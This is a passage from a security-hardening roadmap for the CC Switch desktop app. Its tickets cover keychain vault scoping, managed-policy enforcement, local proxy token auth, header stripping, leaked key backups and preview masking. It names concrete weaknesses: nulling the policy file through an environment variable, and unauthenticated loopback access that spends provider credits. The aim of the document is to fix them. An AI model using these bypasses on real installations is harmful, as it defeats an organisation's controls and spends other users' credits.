**Proposal.** Add .github/workflows/upstream-sync.yml (schedule weekly plus workflow_dispatch). Fetch https://github.com/farion1231/cc-switch, then run git merge-tree --write-tree --name-only upstream/main origin/<integration-branch>. Count CONFLICT lines, list the top files by hunk count, diff schema.rs SCHEMA_VERSION / migration list and settings.rs, and create or update an 'upstream-sync' issue via gh. Write the upstream-first policy and drift budget into CONTRIBUTING.md. Mirroring upstream onto fork main by fast-forward only works while main has no fork-only commits, so use a dedicated upstream-mirror branch instead.

**Also covers**

- I2-19: Keep high-churn preset files upstream-shaped and generate Gemini JSON from them

**Acceptance criteria**

- [ ] The workflow runs weekly and opens or updates a drift issue
- [ ] An alert fires when upstream's SCHEMA_VERSION changes
- [ ] CONTRIBUTING documents the upstream-first rule and the drift budget
- [ ] The Gemini preset diff against upstream is empty or fully generated

Sources: I2-18 (verified:confirmed), I2-19 (verified:confirmed)

### CCS-046 — Harden the vault: per-DB namespace, Windows 2,560-byte limit, no memory backend in release, resolve outside the DB mutex

`fix` · **P2** · M1 · track C (Security hardening) · severity medium · effort L · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B09 (e1d0d5de6).

**Problem.** Say a work profile and a personal profile both have claude/default. Changing the key in one overwrites the other profile's keychain item. Deleting the provider in one (forget_stale) deletes the other's item. The second profile then asks for the key again, or silently sends the first profile's key to its own endpoint.

**Verification notes.** secret_ref (provider_vault.rs:103-110@pr1) is <app>/<id><pointer>, and account_for (L112-114) prefixes 'provider/'. The keychain service is the constant com.ccswitch.desktop (secrets/mod.rs:28), so nothing scopes accounts to a database. get_app_config_dir honours an override (config.rs:370-373, app_store.rs:25), which lets one OS user have several databases. Every first-run import creates id 'default' (live.rs:1112). extract (L199-207) overwrites and forget_stale (L557-563) deletes the shared account. PROBE_ACCOUNT (L408) is shared too. The mechanism is real, but it needs two vault-enabled databases with identical provider ids under one OS user (switching the config-dir override, or restoring a backup into another directory). That is uncommon, so I lowered severity to low.

**Evidence**

- `src-tauri/src/secrets/provider_vault.rs:103` @pr1 — secret_ref has no database scope; account_for at L112
- `src-tauri/src/secrets/mod.rs:28` @pr1 — Single keychain service
- `src-tauri/src/secrets/provider_vault.rs:408` @pr1 — Shared probe account
- `src-tauri/src/config.rs:370` @pr1 — Config-dir override allows several databases
- `src-tauri/src/secrets/provider_vault.rs:266` @pr1 — migrate_rows_to_vault stops at the first failing row
- `src-tauri/src/secrets/provider_vault_admin.rs:145` @pr1 — Only rows[..done] persisted; deterministic order means the same stop each retry
- `src-tauri/src/secrets/mod.rs:84` @pr1 — TooLong mapped to SecretError::Failed
- `src-tauri/src/secrets/provider_vault.rs:534` @pr1 — for_storage falls back inline on every save
- `src-tauri/src/secrets/mod.rs:210` @pr1 — 'memory' honoured in every build
- `src-tauri/src/secrets/provider_vault.rs:413` @pr1 — check_available passes for MemoryBackend

**Proposal.** 1) On first vault enable, generate a random vault id (UUID v4) and store it in the DB settings table as device-local: restore it with restore_device_local_state and exclude it from export and sync dumps. 2) Change secret_ref to <vault-id>/<app>/<id><pointer> under a new 'cc-switch-secret:v2:' prefix and keep reading v1. Migrate v1 refs once at startup behind a settings flag: copy the item to the new account, rewrite rows, delete the old item. 3) Namespace PROBE_ACCOUNT (L408) by vault id. 4) Test: two Database::memory() instances share one MemoryBackend but have different vault ids; the same provider ids keep separate items; the migration runs once; the vault id never appears in export_sql_string. 5) P1-16 absorbs this ticket if the data-key design is accepted.

**Also covers**

- P1-15: Keep migrating past failing rows and handle the Windows 2,560-byte credential limit in the provider vault
- P1-18: Refuse CC_SWITCH_SECRET_BACKEND=memory in release builds before moving API keys or sync credentials
- P1-21: Re-read unresolved sync credentials from the keychain before each sync
- P1-14: Resolve vault secrets outside the DB mutex, cache misses, roll back import writes

**Acceptance criteria**

- [ ] MemoryBackend test: two databases with identical provider ids keep separate keychain items
- [ ] Legacy accounts are migrated exactly once
- [ ] Vault id never appears in exports or sync
- [ ] Fake backend with a 1,280-char limit: every other row migrates and the failing rows are reported
- [ ] A release build with CC_SWITCH_SECRET_BACKEND=memory or CC_SWITCH_TEST_HOME refuses to enable the vault with a clear message
- [ ] Test backend that fails once then succeeds: the next sync uses the stored password without a restart
- [ ] Test with a blocking backend: other DB calls complete while a list is resolving secrets

Sources: P1-13 (verified:confirmed), P1-15 (verified:partially), P1-18 (verified:partially), P1-21 (verified:confirmed), P1-14 (verified:confirmed) · previous roadmap: CMD-04, DB-02, PRODUCT-01, TEST-37

### CCS-047 — Make managed policy admin-first and fail-closed; enforce it on switch, backfill and import

`fix` · **P2** · M1 · track C (Security hardening) · severity medium · effort M · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-applicable · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B10 (1a0c0624e, 11efbb5e3).

**Problem.** On a managed or shared machine, any of these turns off the org's endpoint allow-list:
- setting one environment variable
- editing the CLI's live config, which backfill imports as-is
- importing a backup

A corrupt policy file also silently disables enforcement, and there is no fail-closed option.

**Verification notes.** Every factual claim checks out. candidate_paths (policy.rs:169-179@pr1) and trusted_public_key (L181-192) both put the env value first. current_status (L257-265) returns the first existing file even when it is ignored, so CC_SWITCH_POLICY_FILE=/dev/null gives Invalid (or SignatureInvalid when a key is set), and enforce_provider_config (L412-419) then does nothing. The only callers are services/provider/mod.rs:2207 (add), 2265 (update) and 4080 (upsert_universal), plus the deep-link gates (parser.rs:17, deeplink_nav.rs:132). switch_inner (L2618), the backfill save (L2852), import_default_config (live.rs:1144), the SQL/sync import paths and the proxy never check. collect_endpoint_hosts (L342-368) only matches literal https?:// in raw strings. The framing is overstated, though. The module doc (L4-11) documents env-first precedence, and PRODUCT-24's own acceptance said 'policy signature failure ignores the file'. An ignored policy is not silent: ManagedPolicyBanner.tsx:32-55 (mounted at App.tsx:161) shows an alert with the source and the error. A policy enforced inside a per-user desktop app cannot stop that same user, who can unset the env var or edit ~/.claude/settings.json directly. So the env override and TOML-escape evasions are guardrail weaknesses, not boundary breaks, and ws:// is not used for provider endpoints. The substantive gap is enforcement coverage: providers that predate the policy can still be switched to, and backfill and imports persist non-compliant configs. Severity medium stands.

**Evidence**

- `src-tauri/src/services/provider/mod.rs:2618` @pr1 — switch_inner: no policy check before the live write
- `src-tauri/src/services/provider/mod.rs:2852` @pr1 — Backfill save_provider without policy check
- `src-tauri/src/services/provider/live.rs:1144` @pr1 — First-run import saved without policy check
- `src-tauri/src/features/policy.rs:169` @pr1 — Env file first (documented); pubkey env first at L181

**Proposal.** 1) Enforcement: call policy::enforce_provider_config in ProviderService::switch_inner (mod.rs:2618) before writing live. In backfill (L2852), skip persisting a non-compliant live config and return a warning. In import_default_config (live.rs:1144), skip the import with a warning. Have Database import paths flag non-compliant rows. Optionally refuse non-compliant hosts in the proxy forwarder. 2) Precedence: check the system policy dir first, and honour CC_SWITCH_POLICY_FILE / CC_SWITCH_POLICY_PUBKEY only when no system policy exists or it sets allowUserOverride: true. Update the module doc (L4-16). 3) Fail-closed: add a failClosed flag, or treat an invalid or unsigned file at the system path as deny-all for provider save and switch, and keep the banner. 4) Host extraction: parse the Codex config with toml and YAML with serde_yaml, walk every string value, and accept any URL scheme, including ws/wss. 5) Tests: env file cannot shadow a system policy (via a test seam for system_policy_dir); an invalid system policy blocks save and switch; switching to a pre-existing non-compliant provider fails; a TOML backslash-u escaped URL and a ws:// URL are detected.

**Acceptance criteria**

- [ ] Test: env file cannot shadow an existing system policy
- [ ] Invalid system policy blocks provider save and switch with a clear error
- [ ] Switching to, backfilling or importing a non-compliant provider is blocked
- [ ] TOML-escape and ws:// cases are detected

Sources: P1-08 (verified:partially) · previous roadmap: PRODUCT-24

### CCS-048 — Proxy token lifecycle: regenerate with hot swap, scrub after validation, opt-in loopback auth, per-app route enforcement

`improve` · **P2** · M1 · track C (Security hardening) · severity medium · effort L · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004, CCS-029

Ticket status (2026-12-16): **partial**. Regenerate with hot swap, scrub after validation, opt-in loopback auth and a ProxyAccessSection UI (show/copy/regenerate, strict toggle) (B10). Remaining: in strict mode, takeover must write the real token instead of PROXY_MANAGED (all placeholder detectors updated); per-app route enforcement.

**Problem.** Any process of any OS user on the machine (shared workstations, CI runners, a malicious npm postinstall script) can POST to 127.0.0.1:15721 and spend every configured provider's credits under the user's identity. Because the roadmap reports SEC-01 closed, nobody will schedule the remaining work.

**Verification notes.** enforce() admits a request without a token whenever the peer is local and Host is safe (access_guard.rs:319-346@pr1). This is by design: module doc lines 10-13, and commit 08bd524 says 'Local takeover keeps working'. Takeover still writes PROXY_TOKEN_PLACEHOLDER = PROXY_MANAGED (services/proxy/mod.rs:31@pr1), and the access token is not used anywhere in services/proxy or adapters. Yet setting_keys.rs:89@pr1 documents the token as 'written into this device's live configs'. SEC-01's acceptance (docs/roadmap/findings/security.md:62@pr1: curl to 127.0.0.1 without the token returns 401) is not met, while STATUS.md:666 and roadmap_index.tsv mark SEC-01 DONE with no note. Residual risk: other OS users, Docker Desktop containers (whose traffic arrives as loopback) and sandboxed local processes can spend provider credits. Same-user processes can read the DB anyway, so strict mode mainly helps multi-user hosts and untrusted local workloads.

**Evidence**

- `src-tauri/src/proxy/server/access_guard.rs:322` @pr1 — local peer plus safe Host bypasses the token
- `src-tauri/src/services/proxy/mod.rs:31` @pr1 — takeover writes PROXY_MANAGED
- `src-tauri/src/database/setting_keys.rs:89` @pr1 — wrong doc: token is not written into live configs
- `docs/roadmap/findings/security.md:62` @pr1 — SEC-01 acceptance: loopback curl without token returns 401
- `src-tauri/src/proxy/handler_context.rs:115` @pr1 — app_config loaded per request; enabled never checked
- `src-tauri/src/services/provider/mod.rs:1019` @pr1 — takeover still writes the constant PROXY_MANAGED placeholder
- `src-tauri/src/database/dao/proxy.rs:75` @pr1 — only get_or_create; add regenerate
- `src-tauri/src/proxy/server/access_guard.rs:65` @pr1 — Inner.token is an immutable String
- `src-tauri/src/proxy/server.rs:144` @pr1 — token read once at start
- `src-tauri/src/database/backup.rs:333` @pr1 — export_sql_to dumps device-local secret settings

**Proposal.** 1) Add a device-local setting such as proxy_require_local_token (Device scope in setting_keys.rs), expose it through GlobalProxyConfig and add a ProxyPanel toggle, default off. 2) Give AccessGuard a hot-updatable flag (same mechanism as P2-03); when it is set, enforce() skips the 'local_peer && host_ok' bypass on every path except /health and /claude-desktop/*. 3) Takeover in strict mode: write the access token instead of PROXY_TOKEN_PLACEHOLDER into the Claude env (ANTHROPIC_AUTH_TOKEN/API_KEY), Codex auth.json OPENAI_API_KEY and the Gemini env (GEMINI_API_KEY); rewrite the live configs when the setting changes. The forwarder already swaps client credentials, and P2-04's scrub keeps the official-Codex check working. The official Codex route carries the ChatGPT login in Authorization, so there the token must go through x-cc-switch-token, e.g. Codex config 'http_headers'/'env_http_headers'; otherwise leave that route exempt. 4) Fix the setting_keys.rs:89 doc text. Set SEC-01 to PARTIAL in docs/roadmap/STATUS.md with a note on the loopback exemption until strict mode ships. 5) Tests: strict-mode guard test (loopback without token returns 401, /health returns 200); takeover writes the token and restores PROXY_MANAGED when turned off.

**Also covers**

- X1-04: Enforce per-app takeover on proxy routes and optionally require the proxy token from loopback clients
- P2-03: Add access-token regeneration with hot swap and keep device-local secrets out of full SQL exports
- P2-04: Scrub the access token from Authorization/x-api-key after the guard validates it

**Acceptance criteria**

- [ ] With strict mode on, curl to 127.0.0.1 without the token returns 401 and makes no upstream call
- [ ] Takeover in strict mode writes the token, and Claude Code, Codex and Gemini requests succeed
- [ ] Turning strict mode off restores the PROXY_MANAGED configs
- [ ] STATUS.md and the setting_keys doc match actual behaviour
- [ ] A request without the token to /v1/messages, /v1/chat/completions, /v1/responses or /v1beta/* returns 401 (one test per route)
- [ ] After Regenerate, the old token gets 401 and the new one succeeds, with no proxy restart
- [ ] Unit test: token in Authorization means the handler sees 'Bearer PROXY_MANAGED'

Sources: P2-05 (verified:confirmed), X1-04 (verified:confirmed), P2-03 (verified:confirmed), P2-04 (verified:confirmed) · previous roadmap: DB-28, PRODUCT-02, PROXY-03, SEC-01, SEC-15

### CCS-049 — Strip Cookie, X-Forwarded-For/X-Real-IP and ChatGPT identity headers before forwarding

`fix` · **P2** · M1 · track C (Security hardening) · severity low · effort S · applies to `pr1-new-code`

Status: main **present** · PR #1 **present** · cray partial · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B10 (fc423ae43, 11efbb5e3).

**Problem.** Client IPs added by a reverse proxy or LAN tooling, and cookies from browser-based clients or IDE plugins, are sent to third-party relays.

**Verification notes.** HeaderPolicy::build skips hop-by-hop headers, CLIENT_HOP_HEADERS (pipeline/headers.rs:35-65@pr1) and credentials, and appends every other client header (headers.rs:233). cookie, x-forwarded-for, x-real-ip and via are in none of those lists; cookie is only redacted in logs (http_client.rs:448-459). Nothing upstream of HeaderPolicy filters them (client_headers is request.headers, forwarder.rs:1192-1193). SEC-15's acceptance (docs/roadmap/findings/security.md:205@pr1: Cookie and X-Internal must not reach a mock upstream) is not met, yet STATUS.md:681 says DONE.

**Evidence**

- `src-tauri/src/proxy/pipeline/headers.rs:35` @pr1 — CLIENT_HOP_HEADERS lacks cookie, x-forwarded-for, x-real-ip, via
- `src-tauri/src/proxy/pipeline/headers.rs:233` @pr1 — all other client headers are appended
- `docs/roadmap/findings/security.md:205` @pr1 — SEC-15 acceptance
- `docs/roadmap/STATUS.md:681` @pr1 — SEC-15 marked DONE
- `src-tauri/src/proxy/forwarder.rs:2050` @upstream — same list
- `src-tauri/src/proxy/forwarder.rs:3205` @cray — 62b25aeb8 drops x-forwarded-for / x-real-ip
- `src-tauri/src/proxy/pipeline/headers.rs:170` @pr1 — Fingerprint/identity headers are stripped only for codex_responses_to_anthropic
- `src-tauri/src/proxy/pipeline/headers.rs:354` @pr1 — is_codex_client_fingerprint_header list
- `src-tauri/src/proxy/pipeline/headers.rs:540` @pr1 — Override-protect list duplicates hop-by-hop names; misses keep-alive, proxy-connection, expect

**Proposal.** Add 'cookie', 'x-forwarded-for', 'x-real-ip', 'via' (and optionally 'x-forwarded-server', 'x-original-forwarded-for') to CLIENT_HOP_HEADERS in pipeline/headers.rs. Add the SEC-15 acceptance test in the headers.rs tests: a HeaderPolicy with client headers Cookie, X-Forwarded-For, X-Real-IP and Via produces none of them, and the existing order tests still pass. The per-adapter allow-list proposed in SEC-15 can follow later. During the cray merge, drop cray's separate is_hop_by_hop_request_header list in favour of this one.

**Also covers**

- I3-12: Strip X-Forwarded-For and X-Real-IP from client headers forwarded upstream
- B2-21: Strip ChatGPT account/org identity headers when Codex traffic goes to non-OpenAI providers

**Acceptance criteria**

- [ ] Mock-upstream test: Cookie, X-Forwarded-For and X-Real-IP sent by the client don't reach the upstream
- [ ] Existing header-order tests pass
- [ ] Forwarded upstream request contains none of these headers
- [ ] A Connection-listed header is not forwarded (unit test)

Sources: P2-18 (verified:confirmed), I3-12 (finder-reported), B2-21 (verified:confirmed) · previous roadmap: PROXY-25, SEC-15

### CCS-050 — Keep project-binding backups that contain API keys out of git and bound their count

`fix` · **P2** · M1 · track C (Security hardening) · severity medium · effort S · applies to `pr1-new-code`

Status: main **not-checked** · PR #1 **not-checked** · cray not-checked · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B08 (dae25b7a6).

**Problem.** Example: a user binds a repo with project_level=true and switches the bound project twice. `<repo>/.claude/` now holds a backup file with the previous provider's API key, shown as untracked. A `git add -A && git commit && git push` publishes the key. Every later switch adds another backup with a key. .gemini/.env itself is usually not ignored either, and the app only adds a warning to the report.

**Verification notes.** write_project_level_scope writes the provider env (ANTHROPIC_AUTH_TOKEN, GEMINI_API_KEY, ...) into `<repo>/.claude/settings.local.json` or `<repo>/.gemini/.env`. Before each change it copies the previous file to `<repo>/.claude/settings.local.json.ccswitch-backup-YYYYmmdd-HHMMSS`. Claude Code git-ignores settings.local.json, but not the `.ccswitch-backup-*` siblings. Nothing deletes old backups.

**Evidence**

- `src-tauri/src/services/project_binding.rs:237` @pr1 — backup_existing: <file>.ccswitch-backup-<stamp> next to the target, never pruned
- `src-tauri/src/services/project_binding.rs:556` @pr1 — every changed write of .claude/settings.local.json / .gemini/.env creates a new backup
- `src-tauri/src/services/project_binding.rs:584` @pr1 — only a warning for .gemini/.env containing the key

**Proposal.** Store backups under ~/.cc-switch/backups/project-bindings/<hash(root)>/ (0600) instead of inside the repository. Alternatively, write them under .git/ and keep at most N per file. Before writing a project-level file, check `git check-ignore` (or parse .gitignore / .git/info/exclude). If the target is not ignored, append it to `.git/info/exclude` (local, not committed) or refuse with an actionable error. Add a cleanup of existing `*.ccswitch-backup-*` files on unbind.

**Acceptance criteria**

- [ ] No file containing a secret is created inside the bound directory except the target config file
- [ ] The target file is git-ignored (verified via git check-ignore) or the write is refused
- [ ] Backups are pruned to a fixed count per file

Sources: P6-05 (finder-reported)

### CCS-051 — Mask secrets in the live-write diff preview and universal-provider preview

`improve` · **P2** · M1 · track C (Security hardening) · severity medium · effort S · applies to `pr1-new-code`

Status: main **not-applicable** · PR #1 **present** · cray not-applicable · upstream not-checked · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B06 (4626e7dcd).

**Problem.** Opening 'Preview changes' during a screen share or recording exposes two full API keys. This is the only new view that shows secrets unmasked by default.

**Verification notes.** preview_live_write builds the plan from get_provider_by_id (vault-resolved) plus common config (commands/adapters.rs:79-112@pr1), and describe_changes returns the full before/after text and an unredacted line_diff (adapters/plan.rs:58-77@pr1). LiveWritePreviewDialog renders file.unifiedDiff line by line (LiveWritePreviewDialog.tsx:139-146@pr1). A Claude switch normally changes ANTHROPIC_AUTH_TOKEN, so both keys appear in cleartext, and the full `before`/`after` strings also reach the webview.

**Evidence**

- `src/components/providers/LiveWritePreviewDialog.tsx:139` @pr1 — renders unifiedDiff verbatim
- `src-tauri/src/commands/adapters.rs:79` @pr1 — preview_live_write builds diff from resolved settings, no redaction
- `src/components/universal/UniversalProviderFormModal.tsx:144` @pr1
- `src/components/universal/UniversalProviderFormModal.tsx:618` @pr1
- `src/components/env/EnvWarningBanner.tsx:349` @pr1

**Proposal.** Redact secret-looking values (reuse the config-history redaction rules) in describe_changes before diffing, show a stable fingerprint such as `sk-…abcd`, and drop or redact the before/after fields of PlannedFileChange sent to the UI.

**Also covers**

- F4-18: Universal-provider preview shows the API key in plaintext; env-banner confirm dialog nests <p> in <p>

**Acceptance criteria**

- [ ] Preview of a switch between two keyed providers shows no full key in the DOM
- [ ] Changed keys still render as a changed line with a fingerprint
- [ ] Rust unit test for the redaction in build_live_write_plan
- [ ] EnvWarningBanner shows key-like values masked by default

Sources: P7-11 (spot-checked:confirmed), F4-18 (verified:confirmed)

## M2 Correctness (weeks 6-10)

### CCS-052 — Preserve CLI live-config edits made during proxy takeover on restore and hot switch

`fix` · **P1** · M2 · track D (Proxy correctness) · severity high · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B12 (648ad809c, a33906f47).

**Problem.** With Claude takeover on, the user runs /plugin install or /model, or adds a hook, statusLine or user-level permission rule, and Claude Code writes it into ~/.claude/settings.json. The next failover/hot switch, or the next quit/stop of CC Switch, rewrites the file from the DB and the change silently disappears. For Codex, the [projects.'<path>'] trust_level tables that Codex appends to config.toml during takeover are dropped on every failover switch and on exit, so Codex asks to trust the directory again. Failover users hit this repeatedly because every switch rewrites live.

**Verification notes.** Confirmed on main and unchanged on PR1. Restore writes the DB backup verbatim over the live file (services/proxy/restore.rs:64-91@pr1, write at :88; services/proxy.rs:1786-1813@main). Nothing ever refreshes the backup from live. Hot switch regenerates the backup from the provider (hot_switch.rs:199 update_live_backup_from_provider_inner@pr1; services/proxy.rs:2295@main), keeping only mcp_servers/auth from the old backup for Codex/Grok. It also rebuilds the Claude live file from provider + common config (hot_switch.rs:7-22 and :377-389@pr1). So keys that Claude Code, Codex or the user add while takeover is on are dropped at every Claude hot switch and again at disable/exit (exit restore lib.rs:1376@pr1). Examples: enabledPlugins, permissions, hooks, Codex [projects] trust, new [mcp_servers]. The normal non-takeover switch backfills live into the provider first (services/provider/mod.rs:2765/2837@pr1); the takeover path has no equivalent. No test in services/proxy/tests@pr1 covers edits made during takeover.

**Evidence**

- `src-tauri/src/services/proxy/restore.rs:88` @pr1 — restore writes the DB backup verbatim over the current live file
- `src-tauri/src/services/proxy/hot_switch.rs:199` @pr1 — update_live_backup_from_provider_inner regenerates the backup from the provider
- `src-tauri/src/services/proxy/hot_switch.rs:7` @pr1 — Claude live rebuilt wholesale from provider + common config during hot switch
- `src-tauri/src/lib.rs:1376` @pr1 — exit path restores via stop_with_restore_keep_state
- `src-tauri/src/services/proxy/restore.rs:85` @pr1 — backup written verbatim
- `src-tauri/src/services/proxy/takeover.rs:643` @pr1 — backup is a snapshot taken at takeover start
- `src-tauri/src/services/proxy/hot_switch.rs:228` @pr1 — MCP preservation only when the backup is rebuilt on hot switch

**Proposal.** Treat the backup as the original values of the keys takeover owns, not a full snapshot. (1) Define owned keys per app: Claude settings.json env ANTHROPIC_BASE_URL/ANTHROPIC_AUTH_TOKEN/ANTHROPIC_API_KEY plus the model env keys takeover writes; Codex config.toml model_provider, the [model_providers.<id>] table and auth.json OPENAI_API_KEY; Gemini .env GOOGLE_GEMINI_BASE_URL/GEMINI_API_KEY; Grok base_url/api_key. (2) In restore_live_config_for_app_with_fallback_inner: read the current live file, overwrite only the owned keys with the backup values (toml_edit for Codex to keep formatting) and write the merge. Fall back to the verbatim backup only when live is missing or unparseable. (3) In update_live_backup_from_provider_inner and sync_claude_live_from_provider_while_proxy_active: patch the owned keys into the existing backup/live instead of rebuilding from the provider. (4) Tests in services/proxy/tests: enable takeover, then add enabledPlugins/permissions to Claude live, a [projects] trust entry and an [mcp_servers] table to Codex config.toml, and an extra var to Gemini .env. Hot switch, disable, and assert the added keys survive and the owned keys equal their pre-takeover values. Natural home: the takeover adapter from B1-04.

**Also covers**

- P5-08: Re-apply MCP/user edits made during proxy takeover instead of restoring a stale snapshot

**Acceptance criteria**

- [ ] Test: Claude takeover on, add enabledPlugins and a hooks entry to the live settings.json, hot-switch providers, then stop_with_restore: both keys are present in the restored file
- [ ] Test: Codex takeover on, append a [projects.'/tmp/x'] trust table to live config.toml, trigger a hot switch and then disable takeover: the table survives both
- [ ] Takeover-managed keys (proxy URL, PROXY_MANAGED, model overrides) never leak into the backup or the common-config snippet
- [ ] With no live edits, restored files are byte-identical to today; existing Codex regression tests stay green
- [ ] An MCP server added during takeover is still in config.toml after the proxy stops

Sources: B1-01 (verified:confirmed), P5-08 (finder-reported)

### CCS-053 — Serialize proxy lifecycle and per-app takeover teardown with one lock (start/stop, profile apply)

`fix` · **P1** · M2 · track D (Proxy correctness) · severity medium · effort L · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray partial · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B12 (b2b0f6fa1).

**Problem.** (a) The startup restore (claude) and a user or tray action (codex) both call start() in the first seconds. With the default fixed port, the second bind fails with 'Address already in use' and that app's takeover errors even though the proxy is running; at startup this also wipes that app's flag. (b) The user turns Claude off while turning Codex on (separate switches). Claude's disable sees no enabled app and stops the server, then Codex commits enabled=1 with its live file pointing at the stopped proxy, so the Codex CLI fails until the user toggles again.

**Verification notes.** Confirmed and still present on PR1. ProxyService holds only db, server, app_handle and switch_locks (services/proxy/mod.rs:67-73@pr1); there is no lifecycle lock. start() (mod.rs:105-158) checks the server slot (L128) and stores the new server (L156) in separate steps around the awaited bind. So concurrent starts from the startup restore task, tray Auto and a UI toggle can all pass the check. In set_takeover_for_app(false), the any_enabled check and the stop (takeover.rs:256-269@pr1) run under only that app's lock. That can stop the server under another app's enable that has already written live but not yet committed enabled=1, leaving its live file pointing at a dead port. PR1's SVC-43/SVC-50 fixes make update_config and stop safer but add no serialization. Cray is partial: MUTATION_LOCK serializes set_takeover, stop_with_restore, tray Auto and startup restore, but start_proxy_server and ProxyService::start itself remain check-then-act.

**Evidence**

- `src-tauri/src/services/proxy/mod.rs:105` @pr1 — start(): check at L128, store at L156, no lifecycle lock
- `src-tauri/src/services/proxy/takeover.rs:258` @pr1 — any_enabled + stop decided under a single app lock
- `src-tauri/src/services/proxy/mod.rs:67` @pr1 — ProxyService fields: no lifecycle mutex
- `src-tauri/src/services/proxy/restore.rs:59` @pr1 — lock held only around the restore step
- `src-tauri/src/services/proxy/mod.rs:249` @pr1 — delete_all_live_backups outside any per-app lock
- `src-tauri/src/services/proxy/hot_switch.rs:382` @pr1 — Claude live rewritten whenever a backup exists (not gated on live_taken_over)
- `src-tauri/src/services/proxy/takeover.rs:303` @pr1 — disable_takeover_for_app_sync takes no lock
- `src-tauri/src/services/proxy/takeover.rs:310` @pr1 — no switch_locks.lock_for_app
- `src-tauri/src/services/profile.rs:581` @pr1
- `src-tauri/src/services/proxy/mod.rs:501` @pr1

**Proposal.** Add lifecycle: Arc<tokio::sync::Mutex<()>> to ProxyService. Hold it in start, stop, stop_with_restore(_keep_state) and the update_config restart. In set_takeover_for_app, hold it around 'ensure server running, then take over' and around 'restore, then stop if no app is enabled or enabling'. Track enabling apps in an in-memory set guarded by the lifecycle lock so any_enabled counts in-progress enables. Lock order: lifecycle first, then the per-app switch lock, never the reverse; hot switches take only the per-app lock. Make start() idempotent: if a server is running, return its info. Tests: two concurrent start() calls produce one bind and Ok for both. Concurrent enable(claude) and disable(codex) leave the server running with Claude taken over.

**Also covers**

- B1-10: Hold the per-app switch lock across the whole takeover teardown sequence
- P5-09: Take the per-app switch lock in disable_takeover_for_app_sync_async and fix its misplaced docs
- X2-10: Take the per-app switch lock when profile apply disables proxy takeover
- B7a-08: Take the per-app switch lock for update/add/sync live writes and read providers after locking

**Acceptance criteria**

- [ ] Test: 20 concurrent start() calls yield exactly one bound server, and all return the same port
- [ ] Test: concurrently disable claude and enable codex 100 times: whenever codex.enabled=1 afterwards, the server is running
- [ ] Startup restore and a concurrent UI takeover call never produce an AddrInUse error
- [ ] Concurrency test: run stop_with_restore and hot_switch_provider('claude', B) together via tokio::join! for 200 iterations: whenever enabled=0, the final live file never contains PROXY_MANAGED
- [ ] A concurrent toggle test (enable plus profile apply) ends with enabled matching the backup's presence
- [ ] The disable-takeover path acquires the per-app switch lock (code review plus a test using lock_switch_for_test that shows it waits)
- [ ] No AppState::new outside app setup and tests (grep)

Sources: B1-11 (verified:confirmed), B1-10 (verified:confirmed), P5-09 (finder-reported), X2-10 (finder-reported), B7a-08 (verified:confirmed) · previous roadmap: CMD-19, SVC-16, SVC-43, SVC-50

### CCS-054 — Make the raw Anthropic transport honor system/env proxies and proxy credentials

`fix` · **P1** · M2 · track D (Proxy correctness) · severity high · effort M · applies to `main+pr1`

Status: main **present** · PR #1 **present** · cray present · upstream present · depends on CCS-004

Ticket status (2026-12-16): **done**. Done in B13 (c3a523681).

**Problem.** (1) A user whose network needs the OS proxy or HTTPS_PROXY, with no proxy configured in CC Switch, has working OpenAI/Codex/Gemini traffic, but every native Anthropic request connects directly and times out or is blocked. These failures are Retryable ForwardFailed, so they are recorded against provider health and open breakers on healthy providers. (2) With an explicit proxy password such as 'p@ss#1', every native Anthropic request gets 407, because the raw path sends 'p%40ss%231'; reqwest-path providers keep working. (3) If the header-case peek in server.rs:157-175 fails, the request goes direct and bypasses the configured proxy.

**Verification notes.** Confirmed on PR #1 by reading the code. Three separate defects:
(1) System and env proxies are ignored on the raw path. Only the explicit global proxy reaches it: forwarder.rs:1110@pr1 passes http_client::get_current_proxy_url(), which returns only the configured URL (http_client.rs:247-252@pr1). The pooled reqwest client, by contrast, follows env and system proxies when none is configured (http_client.rs:337-352@pr1; reqwest system-proxy feature in Cargo.toml:65@pr1). select_transport picks HyperRaw for every native Anthropic upstream unless a SOCKS proxy is configured (pipeline/transport.rs:47-57@pr1). So with only a system or env proxy set (the usual Clash or corporate setup), native Anthropic traffic goes direct while every other provider goes through the proxy.
(2) Proxy credentials are not percent-decoded. connect_via_proxy builds Proxy-Authorization from parsed.username() and parsed.password() (hyper_client.rs:837-844@pr1). The url crate returns these percent-encoded, and the settings UI encodes them with encodeURIComponent (GlobalProxySettings.tsx:72-73@pr1). Any credential containing @ : % # / or non-ASCII is therefore sent still encoded, and the proxy answers 407. reqwest percent-decodes the same URL (reqwest 0.12 src/proxy.rs:749-750) and works.
(3) The fallback client bypasses the proxy. When header-case capture finds no matching request head, it returns an empty map (server/header_capture.rs:58-62@pr1). send_request then skips the raw block and goes straight to global_hyper_client(), which has no proxy support (hyper_client.rs:85-102 and 399-418@pr1). This bypasses even an explicit proxy, because should_fall_back's proxy guard (hyper_client.rs:131-145@pr1) only covers raw-path failures.
cray and upstream have the same code.

**Evidence**

- `src-tauri/src/proxy/hyper_client.rs:837` @pr1 — Proxy-Authorization is built from percent-encoded username()/password() and never decoded
- `src-tauri/src/proxy/forwarder.rs:1110` @pr1 — The raw path gets only the explicit proxy (get_current_proxy_url), never the system/env proxy that reqwest follows
- `src-tauri/src/proxy/http_client.rs:337` @pr1 — The pooled client follows the system proxy when no explicit proxy is set, so the two stacks diverge
- `src-tauri/src/proxy/pipeline/transport.rs:47` @pr1 — select_transport chooses HyperRaw whenever no SOCKS proxy is configured

**Proposal.** (a) In connect_via_proxy, percent-decode the username and password before base64 (percent_encoding::percent_decode_str(..).decode_utf8_lossy(); the crate is already in the tree through url). Add a unit test against a mock CONNECT proxy using http://user%40corp:p%3Aw%25d@127.0.0.1:PORT that asserts the Basic credential decodes to 'user@corp:p:w%d'.
